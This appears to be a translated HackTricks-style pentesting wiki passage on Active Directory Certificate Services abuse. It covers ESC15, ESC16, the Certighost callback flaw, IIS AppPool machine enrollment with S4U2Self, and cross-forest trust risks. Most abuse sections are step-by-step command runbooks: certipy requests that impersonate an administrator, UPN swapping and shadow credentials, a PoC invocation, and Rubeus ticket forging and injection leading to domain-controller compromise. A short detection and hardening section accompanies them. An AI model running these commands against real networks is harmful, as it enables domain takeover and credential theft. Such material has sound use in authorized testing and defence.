У [изворном истраживању ESC15](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) објашњено је како смернице апликације наведене у захтеву за шаблон V1 могу да замене конфигурисану проширену употребу кључа на **неисправљеном издавачком CA серверу**.<sup>[[15]](#references)</sup> Кандидату је потребан и објављен шаблон за који је дозвољен упис, који дозвољава потребна својства предмета/захтева и нема препреку у виду обавезног одобрења или потписа. Само право уписа не доказује да је напад изводљив. Употреба агента за захтеве сертификата може додатно да зависи од одговарајућег другог шаблона и ограничења агента за упис; пре него што тврдите да је тај пут могућ, проверите стање закрпа CA сервера и исход издавања.

### <span class="translation-source-anchor" id="abuse-7"></span>Злоупотреба

[Документација за ескалацију привилегија у Certipy-ју](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) садржи детаљније примере употребе.<sup>[[14]](#references)</sup>


Команда `find` у алатки Certipy може да помогне у проналажењу шаблона V1 који су потенцијално подложни ESC15 ако CA сервер није закрпљен.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Сценарио A: директно лажно представљање преко протокола Schannel

**1. корак: Затражите сертификат и уметните смерницу апликације „Client Authentication“ и UPN циља.** Нападач `attacker@corp.local` циља налог `administrator@corp.local` користећи шаблон V1 „WebServer“ (који дозвољава да подносилац уписа зада предмет).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: рањиви шаблон V1 са опцијом „Подносилац уписа задаје предмет“.
- `-application-policies 'Client Authentication'`: умеће OID `1.3.6.1.5.5.7.3.2` у проширење Application Policies захтева за потпис сертификата (CSR).
- `-upn 'administrator@corp.local'`: поставља UPN у SAN-у ради лажног представљања.

**2. корак: Аутентификујте се преко протокола Schannel (LDAPS) помоћу прибављеног сертификата.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Scenario B: Impersonacija putem PKINIT/Kerberos-a zloupotrebom Enrollment Agenta

**Korak 1: Zatražite sertifikat iz V1 predloška (sa opcijom „Enrollee supplies subject“) i ubacite Application Policy „Certificate Request Agent“.** Ovaj sertifikat je namenjen napadaču (`attacker@corp.local`) kako bi mogao da postane agent za upis. Ovde se ne navodi UPN za identitet samog napadača, jer je cilj da dobije mogućnost delovanja kao agent.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: Ubacuje OID `1.3.6.1.4.1.311.20.2.1`.

**Korak 2: Upotrebite sertifikat „agenta“ da biste zatražili sertifikat u ime privilegovanog ciljnog korisnika.** Ovo je korak sličan ESC3, u kom se sertifikat iz Koraka 1 koristi kao sertifikat agenta.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Korak 3: Autentifikujte se kao privilegovani korisnik pomoću sertifikata „u ime“.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Bezbednosno proširenje onemogućeno na CA-u (globalno) – ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Objašnjenje

**ESC16 (eskalacija privilegija zbog nedostajućeg proširenja szOID_NTDS_CA_SECURITY_EXT)** opisuje globalno potiskivanje SID proširenja **szOID_NTDS_CA_SECURITY_EXT** na nivou CA-a. Ovo je pokazatelj konfiguracije, a ne dokaz da se sertifikat može upotrebiti za autentifikaciju kao drugi nalog. Za impersonaciju je takođe potrebna kontrola nad atributima ili mapiranjem relevantnog naloga, predložak za autentifikaciju klijenta u koji je moguće upisati sertifikat i putanja mapiranja sertifikata koju prihvata stvarni kontroler domena ili servis. Zakrpovani KDC u režimu pune primene odbacuje sertifikate bez SID proširenja, osim ako imaju drugo snažno mapiranje; postupak Kerberos autentifikacije koji koristi samo UPN, opisan u nastavku, važi za starije KDC-ove ili KDC-ove u režimu kompatibilnosti koji i dalje prihvataju slabo mapiranje. Pogledajte [Microsoftove smernice za mapiranje sertifikata i sprovođenje pravila](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Više o ovom principu možete saznati i u ovom članku:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Злоупотреба

Sledeći istorijski primer Kerberos autentifikacije koja koristi samo UPN zasnovan je na [Certipy dokumentaciji za ESC16](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Za ovo je potreban KDC koji i dalje prihvata dobijeno slabo mapiranje; `StrongCertificateBindingEnforcement=1` više nije podržana zamenska postavka nakon Windows bezbednosnog ažuriranja od 9. septembra 2025.<sup>[[14]](#references)</sup>

Da biste utvrdili da li je okruženje Active Directory Certificate Services (AD CS) ranjivo na **ESC16**

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Korak 1: Očitajte početni UPN naloga žrtve (opciono – za vraćanje vrednosti).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Korak 2: Promenite UPN naloga žrtve u `sAMAccountName` ciljnog administratora.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Korak 3: (Ako je potrebno) Pribavite akreditive za nalog „žrtve“ (npr. pomoću Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Korak 4: Zatražite sertifikat kao korisnik „žrtva“ iz predloška za autentifikaciju klijenta za koji nalog može da podnese zahtev (npr. „User“) na CA-u konfigurisanom za ESC16.** CA izostavlja SID bezbednosno proširenje iz izdatog sertifikata, ali samo to ne uspostavlja upotrebljivo mapiranje za autentifikaciju. Podesite promenljivu okruženja za keš Kerberos akreditiva (komanda ljuske):

```bash
export KRB5CCNAME=victim.ccache
```

Zatim zatražite sertifikat:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Korak 5: Vratite UPN naloga „žrtve“.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Korak 6: Na starijem KDC-u ili KDC-u u režimu kompatibilnosti koji prihvata ovo slabo mapiranje, autentifikujte se kao ciljni administrator.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Zamena identiteta putem povratnog poziva Rogue LDAP/LSA chase (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Objašnjenje

**Certighost** zloupotrebljava **putanju za AD CS upis sa praćenjem / povratnim pozivom** u kojoj CA veruje atributima zahteva koje dostavlja podnosilac da bi utvrdio identitet koji treba da bude naveden u izdatom sertifikatu. U javno dostupnom PoC-u, posebno oblikovan zahtev sadrži:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: host/IP adresa koju kontroliše napadač i koju će CA kontaktirati
- **`rmd`**: **DNS ime ciljnog kontrolera domena** za koje se napadač predstavlja

Ako CA prati tu putanju, povezaće se sa napadačem preko **SMB/LSA (`445`)** i **LDAP-a (`389`)**. Napadač koristi **stvarni račun računara** (obično kreiran pomoću podrazumevane vrednosti **`ms-DS-MachineAccountQuota`**) da bi se sesija povratnog poziva autentifikovala kao važeći principal domena, ali lažne usluge vraćaju atribute identiteta **ciljnog kontrolera domena** :

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Ako CA **ne veže kriptografski vraćeni identitet za autentifikovani principal povratnog poziva**, može da izda sertifikat za **kontroler domena** , iako se sesija autentifikovala pomoću računa računara koji kontroliše napadač. Zbog toga se ova ranjivost konceptualno razlikuje od **Certifried**: umesto menjanja AD atributa kao što je `dNSHostName`, napadač **zamenjuje podatke o identitetu tokom razrešavanja povratnog poziva CA**.<sup>[[2]](#references)</sup>

**Korisni preduslovi:**

- **Akreditivi domena** sa niskim privilegijama
- Mogućnost **kreiranja ili ponovne upotrebe računa računara**
- Mogućnost mrežnog pristupa sa **CA** do portova **`389` i `445`** koje kontroliše napadač
- Ranjiva/nezakrpljena putanja za obradu zahteva CA (Microsoftovo ažuriranje od **14. jula 2026.** dodalo je **proveru kontrolera domena za `cdc`** i **poređenje razrešenog SID-a**)

Dobijeni **`.pfx`** zatim može da se koristi za **PKINIT**, čime se dobija **`.ccache`** , a u toku rada objavljenog PoC-a i **NT heš ciljnog kontrolera domena**, što je obično dovoljno za **potpuno kompromitovanje domena**.

### <span class="translation-source-anchor" id="abuse-9"></span>Злоупотреба

Javno dostupan PoC automatizuje ceo lanac:<sup>[[1]](#references)</sup>

1. Kreirajte ili ponovo upotrebite **račun računara** koji kontroliše napadač.
2. Pokrenite **lažne LDAP i SMB/LSA preslušivače** na portovima `389` i `445`.
3. Pošaljite zahtev za sertifikat koji sadrži **`cdc`** i ciljne atribute **`rmd`** pod kontrolom napadača.
4. Neka se CA autentifikuje prema lažnim slušačima kao kontrolisani mašinski nalog, ali na upite o identitetu odgovorite atributima **ciljnog DC-a** .
5. Primite **DC sertifikat** koji je potpisao CA, a zatim ga upotrebite za **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Korisne oznake za izvršavanje iz PoC-a:

- `--listener <ip>`: izričito izaberite IP adresu za povratnu vezu koja se oglašava u `cdc`
- `--computer-name <NAME$>`: ponovo upotrebite postojeći mašinski nalog umesto da kreirate novi

**Operativne napomene:**

- PoC zahteva **root** privilegije zato što vezuje **privilegovane portove** `389` i `445`.
- Uspešna eksploatacija lokalno zapisuje **DC `.pfx`** i **Kerberos `.ccache`** .
- Pošto se sertifikat mapira na **nalog kontrolera domena**, naredne radnje mogu da obuhvate **Kerberos autentifikaciju zasnovanu na sertifikatu**, **DCSync** i ponovnu upotrebu dobijenog **NT heša mašinskog naloga**.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Upis IIS AppPool-a u ime administratora na istom hostu

IIS skup aplikacija pokrenut kao `ApplicationPoolIdentity` koristi **računarski nalog** svog hosta za pristup mrežnim resursima. Stoga izvršavanje koda kao `IIS AppPool\<POOL>` zadržava niske privilegije u lokalnom tokenu, ali može da podnese zahtev za AD CS koji CA autentifikuje kao `HOST$`; ovo je prelazak na drugi identitet za odlaznu vezu, a ne lažno predstavljanje tokena niti lokalno podizanje privilegija u stilu Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Za ovaj lanac su potrebni IIS host pridružen domenu, Enterprise CA dostupan preko RPC-a, objavljen šablon za autentifikaciju mašine za koji računar ima pravo upisa, podrška za PKINIT i dostupnost KDC-a/SMB-a. Prilagođeni identitet skupa aplikacija menja odlazni principal, zato proverite da li skup zaista koristi `ApplicationPoolIdentity` pre nego što pretpostavite da je u pitanju `HOST$`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Upis pomoću ključa pod kontrolom napadača

Generišite par ključeva i CSR van IIS servera i sačuvajte privatni ključ. Sa kompromitovanog radnog procesa pošaljite **samo CSR** . [ASPX PoC Certi-Bhai](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) instancira `CertificateAuthority.Request`, postavlja `CertificateTemplate:Machine`, poziva `ICertRequest::Submit` i vraća izdat sertifikat. Koristite konfiguracioni niz CA `CAHOST\CA-NAME`; uobičajeni šablon `Machine` formira predmet na osnovu AD-a, pa podaci o predmetu/SAN-u koje dostavlja podnosilac zahteva nisu potrebni.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Uparite vraćeni sertifikat sa **odgovarajućim sačuvanim ključem**. `certutil -MergePFX machine_cert.cer machine_cert.pfx` funkcioniše samo kada Windows već može da poveže sertifikat sa dostupnim privatnim ključem; za odvojene PEM datoteke eksplicitno napravite PKCS#12:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Upotrebite PFX za PKINIT i sačuvajte vraćeni TGT računara u obliku base64, umesto da ga odmah ubacite:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self i zamena usluge na istom hostu

S4U2Self омогућава услузи да прибави тикет **за себе** који садржи податке о овлашћењима другог корисника. Помоћу TGT-а рачунара, Rubeus може да затражи тај тикет за привилегованог корисника, измени назив услуге у враћеном KRB-CRED-у у CIFS и убаци га. Ово је локални примитив „делегирај самом себи“: не захтева S4U2Proxy нити унос `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Замењени тикет могу да користе само услуге на **истом рачунарском налогу/кључу** (овде, CIFS на `HOST`). То није поново употребљив Administrator тикет за друге рачунаре у домену. Такође, приказани резултат је привилеговани SMB/приступ систему датотека као Administrator; за добијање локалног процеса `NT AUTHORITY\SYSTEM` и даље је потребан засебан корак удаљеног извршавања.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Otkrivanje i ojačavanje zaštite

- На CA-у, упоредите догађаје Certification Services **4886** (захтев примљен) и **4887** (издат) да бисте открили неочекиване захтеве за шаблон `Machine` од налога IIS сервера.<sup>[[19]](#references)[[24]](#references)</sup>
- На DC-овима, догађај **4768** садржи поља сертификата када се користи претходна аутентификација сертификатом; генеришите упозорење за неуобичајене PKINIT TGT захтеве налога веб-сервера. Затим проверите захтеве **4769** који укључују привилеговани идентитет под лажним представљањем и исти хост. Пошто Rubeus `/altservice` мења назив услуге у KRB-CRED-у на страни клијента, немојте захтевати да назив услуге на страни DC-а у догађају 4769 буде `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Потражите процесе `w3wp.exe` који приступају CA RPC крајњим тачкама, неочекивано креирање ASPX датотека, приступ административним дељеним ресурсима помоћу Kerberos аутентификације и активности извлачења тајни. Ограничите приступ апликативног слоја CA RPC/KDC/SMB услугама где је то могуће и уклоните права рачунарских налога за уписивање или шаблоне за аутентификацију рачунара који нису оперативно неопходни.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Компромитовање шума помоћу сертификата објашњено пасивом

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Нарушавање поверења између шума помоћу компромитованих CA-ова

Конфигурација за **уписивање у више шума** релативно је једноставна. Администратори **објављују основни CA сертификат** шуме ресурса **у шумама налога** , а **сертификати корпоративног CA-а** из шуме ресурса **додају се у контејнере `NTAuthCertificates` и AIA у свакој шуми налога**. Појашњења ради, овакав распоред даје **CA-у у шуми ресурса потпуну контролу** над свим осталим шумама за које управља PKI-јем. Ако **нападачи компромитују** овај CA, могли би да **фалсификују** сертификате за све кориснике у шуми ресурса и шумама налога, чиме би се нарушила безбедносна граница шуме.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Права уписа додељена страним принципалима

У окружењима са више шума, треба бити опрезан са корпоративним CA-овима који **објављују шаблоне сертификата** који омогућавају **Authenticated Users или страним принципалима** (корисницима/групама изван шуме којој припада корпоративни CA) **права за упис и уређивање**.\
При аутентификацији преко односа поверења, AD додаје **SID групе Authenticated Users** у корисников токен. Стога, ако домен има корпоративни CA са шаблоном који **додељује групи Authenticated Users права за упис**, корисник из друге шуме потенцијално би могао да **упише сертификат помоћу тог шаблона**. Исто тако, ако шаблон **изричито додељује права за упис страном принципалу**, тиме се **успоставља однос контроле приступа између шума**, који принципалу из једне шуме омогућава да се **упише помоћу шаблона из друге шуме**.

Оба сценарија доводе до **повећања површине напада** са једне шуме на другу. Нападач би могао да искористи подешавања шаблона сертификата како би стекао додатне привилегије у спољном домену.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [aniqfakhrul/CVE-2026-54121 PoC репозиторијум](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n — техничка анализа алатке Certighost](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – блог SpecterOps-а](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Сертификат унапред набављен: злоупотреба услуга сертификата Active Directory](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9, ESC10, графички интерфејс BloodHound, нови начини аутентификације и захтевања и још много тога](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Shadow Credentials: злоупотреба мапирања налога помоћу поверења у кључ ради преузимања налога](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – Прича о (погрешној) употреби проширеног кључа](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – прослеђивање ка услугама сертификата AD преко RPC-а](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12: приступ љусци за CA услуга сертификата AD помоћу YubiHSM-а](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – техника злоупотребе ADCS ESC13](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – техника злоупотребе ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Certipy Wiki – ескалација привилегија (ESC1–ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu: није само још један AD CS ESC](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16: погрешна конфигурација и експлоатација](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – поновно разматрање теме „Delegate 2 Thyself“](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – PoC за регистрацију у AD CS-у преко IIS-а](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – ескалација привилегија из IIS AppPool-а преко RPC крајње тачке AD CS-а](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – идентитети скупа апликација](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Majkrosoft – ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Microsoftove otvorene specifikacije – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – команда pkcs12](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – usluge sertifikacije za reviziju](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – događaj 4768: Zatražen je Kerberos tiket za autentifikaciju](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – događaj 4769: Zatražen je Kerberos tiket za uslugu](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – alat za eksploataciju AD CS-a pomoću PowerShell-a](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
